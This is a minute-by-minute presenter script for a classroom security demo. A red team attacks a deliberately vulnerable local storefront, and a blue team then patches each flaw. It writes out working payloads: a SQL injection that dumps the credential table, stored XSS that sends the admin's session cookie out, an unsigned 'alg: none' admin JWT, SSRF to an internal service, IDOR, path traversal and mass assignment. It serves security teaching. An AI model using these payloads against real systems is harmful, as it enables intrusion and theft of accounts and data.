# Act 1 — Red Team Live Stage Playbook

Minute-by-minute script for the 15-minute classroom demonstration:

- **0:00–1:30** Setup & realism proof
- **1:30–7:00** Act 1 — Red Team live attacks (this document)
- **7:00–13:30** Act 2 — Blue Team live remediation (`docs/blue-team/LIVE_REMEDIATION_GUIDE.md`)
- **13:30–15:00** Architecture recap & Q&A

Target: `https://localhost` (or your own gated demo domain). Gate header: `X-Demo-Gate: tessera-local-dev` (change to your `.env` value / domain if deployed).

> Stage rule: **never rebuild, never restart, never re-import.** Every Repeater tab is prepared before class and re-sent untouched after each Blue Team fix. That is what makes the before/after comparison credible.

---

## Pre-class checklist (5 minutes before)

```powershell
docker compose up -d
& .\scripts\patch.ps1 status                 # expect all 9 = BASELINE
& .\scripts\reset-demo.ps1
python scripts/pentest/verify_exploits.py --mode baseline
```

- [ ] Burp project open; Repeater tabs `01`–`09` prepared and renamed; target `https://localhost:443`.
- [ ] Gate key from `.env` (default `tessera-local-dev`).
- [ ] Victim browser tab signed in as `admin@tessera.edu` (`CourseLab!Admin2026`) — this is the XSS victim.
- [ ] Attacker browser tab signed in as `bob@tessera.edu` (`CourseLab!Bob2026`) — posts the XSS review.
- [ ] Capture Panel tab: `https://localhost/capture/` — click **Clear feed**.
- [ ] Telemetry tab: `https://localhost/telemetry/`.
- [ ] Storefront tab visible at `/` with the academic lab banner.
- [ ] Optional offline insurance: `& .\scripts\offline-fallback.ps1` and `https://tessera.local` in a fallback tab.

If Burp fails on stage, the automated verifier is the fallback (`python scripts/pentest/verify_exploits.py --mode baseline` prints the same PASS/FAIL matrix). Have a terminal tab open with it ready.

---

## 0:00–1:30 — Setup & realism proof

**Who:** both presenters.

1. Open the live site in a normal browser: browse the catalog, open **Hardware Security Token → Details & Reviews**, sign in as a customer, show **Wallet & Invoices** and a clean invoice.
2. Say the line: *"This is a normal, working storefront. No flags, no hints, no 'vulnerable' labels. Everything we are about to do is observable in ordinary HTTP traffic."*
3. Show the **Blue Team Telemetry** tab: currently quiet, only normal events.
4. Show the **Attacker Capture Panel**: empty, with the green “waiting” state.

**Goal:** establish that the app is functional and realistic before breaking it.

---

## 1:30–2:15 — Module 01: no rate limiting → account can be guessed forever

**Burp:** `01-login-bruteforce.http` → Intruder (see `BURP_SETUP.md` §5), 6–10 wrong passwords for `bob@tessera.edu`.

**Expected baseline:**
- Every attempt returns `401 Invalid email or password`.
- No `429`, no lockout, no captcha. Send the correct password at the end → `200`.
- Telemetry shows a stream of `login_failed` events but nothing blocking.

**Talk track:** "The authentication logic is correct — bcrypt, signed JWT, no user enumeration. What is missing is an abuse control: nothing limits how many guesses an attacker can make. With a leaked email list and a 100k-password dictionary, that's an offline-speed guessing game against a live endpoint."

**Blue Team will fix:** Redis sliding-window limiter in `rateLimit.ts` + edge `rate_limit` in the Caddyfile → `429`.

---

## 2:15–3:00 — Module 02: SQL injection in catalog search

**Burp:** `02-sqli-search.http`.

```http
GET /api/products?q=%27%20OR%20%271%27%3D%271
```

**Expected baseline:** `200`, response contains **all 6 products** even though the search term matches nothing. The query was built with string interpolation, so `' OR '1'='1` became SQL.

Optional advanced beat — **credential dump on stage** with `02b-sqli-union.http`:

- Payload: `') OR 1=1 UNION SELECT 1,email,password_hash,'leak','leak',0,0,'x' FROM users--`
- Baseline response mixes product rows with rows where `sku` is a user email and `name` is a bcrypt hash — a full credential-table extraction with one request.

**Talk track:** "Input validation and escaping are not the root fix. The root fix is structural: the query must not be assembled from strings. Parameterized statements send SQL structure and user data in separate protocol channels."

**Blue Team will fix:** `productRepo.ts` → `$1` placeholders + Zod bounds, so the payload is treated as a literal search term (zero rows) and normal search still works.

---

## 3:00–4:15 — Module 03: stored XSS → stolen session cookie

This is the projector showstopper. Three surfaces on screen: attacker Burp, victim storefront, capture panel.

1. **Attacker (Bob):** `03-stored-xss-review.http` posts a 5-star review on product 1 whose body is:

   ```html
   <img src=x onerror="fetch('/api/capture/cb?t=xss&c='+encodeURIComponent(document.cookie)+'&u='+encodeURIComponent(location.href))">
   ```

   Response: `201 Created`.

2. **Victim (Admin):** open the storefront → **Hardware Security Token → Details & Reviews**. The payload renders as raw HTML (`dangerouslySetInnerHTML`) and the `onerror` handler executes in the admin's browser.

3. **Projector:** switch to `https://localhost/capture/`. Within ~1 second the panel shows **Captured session cookie** in oversized monospace — the admin `tessera_token` JWT — with source IP, page URL and timestamp.

4. **Proof of impact:** copy the captured JWT into `03b-stolen-admin-token.http` (`Authorization: Bearer …`) → `/api/admin/overview` returns `200` and the full user table. The attacker is now the admin without ever knowing the password.

**Expected baseline:** capture panel fills; stolen cookie replays successfully.
**Why it works:** raw HTML sink (`dangerouslySetInnerHTML`), non-`HttpOnly` cookie (`res.cookie` without flags), and no CSP to block the inline handler.

**Blue Team will fix:** `ReviewItem.tsx` → escaped React text, `authController.ts` → `HttpOnly; SameSite=Lax; Secure`, Caddyfile → strict CSP. Re-sending the same review and reloading the page leaves the capture panel empty (after `reset-demo`, which clears the malicious review + Redis feed).

---

## 4:15–4:50 — Module 04: IDOR — reading another customer's invoice

**Prerequisite:** Alice's session cookie in `04-idor-invoice.http` (see `BURP_SETUP.md` §3).

```http
GET /api/invoices/2 HTTP/1.1
Cookie: tessera_token=<ALICE>
```

**Expected baseline:** `200` — Alice (`user_id=1`) receives Bob's (`user_id=2`) invoice with order total/status/receipt filename. Changing the number in the URL is the entire attack.

**Talk track:** "Authentication answers 'who are you'. Authorization answers 'may you touch this object'. The endpoint checks the first and completely forgets the second."

**Blue Team will fix:** `invoiceController.ts` binds the query to the verified session user (`WHERE id = $1 AND user_id = $2`) and returns `403`.

---

## 4:50–5:30 — Module 05: SSRF — reaching the isolated internal network

**Burp:** `05-ssrf-webhook.http` (Merchant session cookie).

```json
{"targetUrl":"http://internal-api:9000/metadata"}
```

**Expected baseline:** `200`, `allowed: true`, and a `responsePreview` containing the `internal-api` service metadata — a container on an `internal: true` Docker network that is unreachable from the host or internet. The server fetched the internal URL on the attacker's behalf.

**Talk track:** "Merchant webhook testing is a legitimate feature. The bug is that the feature lets the client choose *where the server connects*. Egress is an authorization boundary, and it is missing entirely."

**Blue Team will fix:** `urlGuard.ts` — HTTPS-only, host allowlist, DNS pre-resolution and blocking of loopback/link-local/RFC 1918/ULA ranges, redirects disabled → `403` and a `webhook_delivery_blocked` event in the Telemetry “Recent Outbound Webhook Deliveries” table.

---

## 5:30–6:10 — Module 06: forged JWT → admin

**Burp:** `06-jwt-alg-none.http`.

The request uses an `alg: none` token with `{"id":1,"email":"alice@tessera.edu","role":"admin"}` and an empty signature:

```http
GET /api/admin/overview HTTP/1.1
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpZCI6MSwiZW1haWwiOiJhbGljZUBtZXJpZGlhbi5lZHUiLCJyb2xlIjoiYWRtaW4ifQ.
```

**Expected baseline:** `200` — the middleware uses `jwt.decode()` and trusts the client-supplied `role` claim, so a completely unsigned token grants admin.

**Talk track:** "A JWT is only a claim until the signature is actually verified against a pinned algorithm and secret, and until privileged roles are re-checked server-side. Here, neither happens."

**Blue Team will fix:** `auth.ts` — `jwt.verify(secret, { algorithms: ['HS256'] })`, fail closed without `JWT_SECRET`, then load `{ id, email, role }` from PostgreSQL → forged token `401`, real customer `403`, real admin `200`.

---

## 6:10–6:50 — Tier 2 bonus beats (optional, only if ahead of schedule)

| Beat | File | Baseline proof | Live fix |
| :--- | :--- | :--- | :--- |
| 07 Path traversal | `07-path-traversal.http` | `GET /api/invoices/1/receipt?file=../../../package.json` → `200` with repo `package.json` | `path.resolve` containment → `400`, `path_traversal_blocked` event |
| 08 Mass assignment | `08-mass-assignment.http` | `PATCH /api/profile` with `{"wallet_cents":99999}` → Alice's wallet becomes `$999.99` | Zod strict allowlist (`displayName`, `bio`) → `400`, `mass_assignment_blocked` event |
| 09 Checkout logic | `09-checkout-negative.http` | `{"quantity":-2}` → `201`, wallet/stock corrupted in the attacker's favour | positive-int bounds + atomic transaction → `400`; coupon race produces `1×201 + 4×409` |

These are off the critical path. If time runs short, mention them and show them in Act 2 or during Q&A.

---

## 6:50–7:00 — Hand-off to Blue Team

State the summary: six live vulnerabilities, all in ordinary HTTP requests, no RCE, no flags. Then hand over:

> "Every attack you just saw is now a fix. She will edit one file per module, in the same order, while I re-send the exact same Repeater tabs untouched. Watch the status codes flip and the Telemetry Panel light up."

Open `docs/blue-team/LIVE_REMEDIATION_GUIDE.md` at the presenter's notes. Keep the capture panel and telemetry tabs on the projector.

---

## Emergency fallbacks (say nothing, fix fast)

| Problem | Recovery |
| :--- | :--- |
| Burp request returns `404` | Missing `X-Demo-Gate` header. Open the gate URL in the browser or re-paste the request file; check `.env` key matches. |
| Burp returns `401` | Session JWT expired or from another role. Re-login and refresh the cookie in that tab. |
| Capture panel empty after posting XSS | Bob's cookie was stale and the review was never stored (`401`), or the victim tab is not signed in / hasn't opened product 1. Re-post and reload the victim page. |
| Burp entirely broken | Terminal: `python scripts/pentest/verify_exploits.py --mode baseline` (shows the same matrix) + rerun the Blue Team side with `verify_exploits.py --mode hardened` after patches. |
| Wrong state after a rehearsal | `& .\scripts\patch.ps1 revert all; & .\scripts\reset-demo.ps1` |

---

## Rehearsal

Do the full run twice: once for timing, once with the Blue Team presenter (hand-off, patch timing, re-send rhythm). Always rehearse ending in **BASELINE** state, then verify with:

```powershell
& .\scripts\patch.ps1 status
python scripts/pentest/verify_exploits.py --mode baseline
```
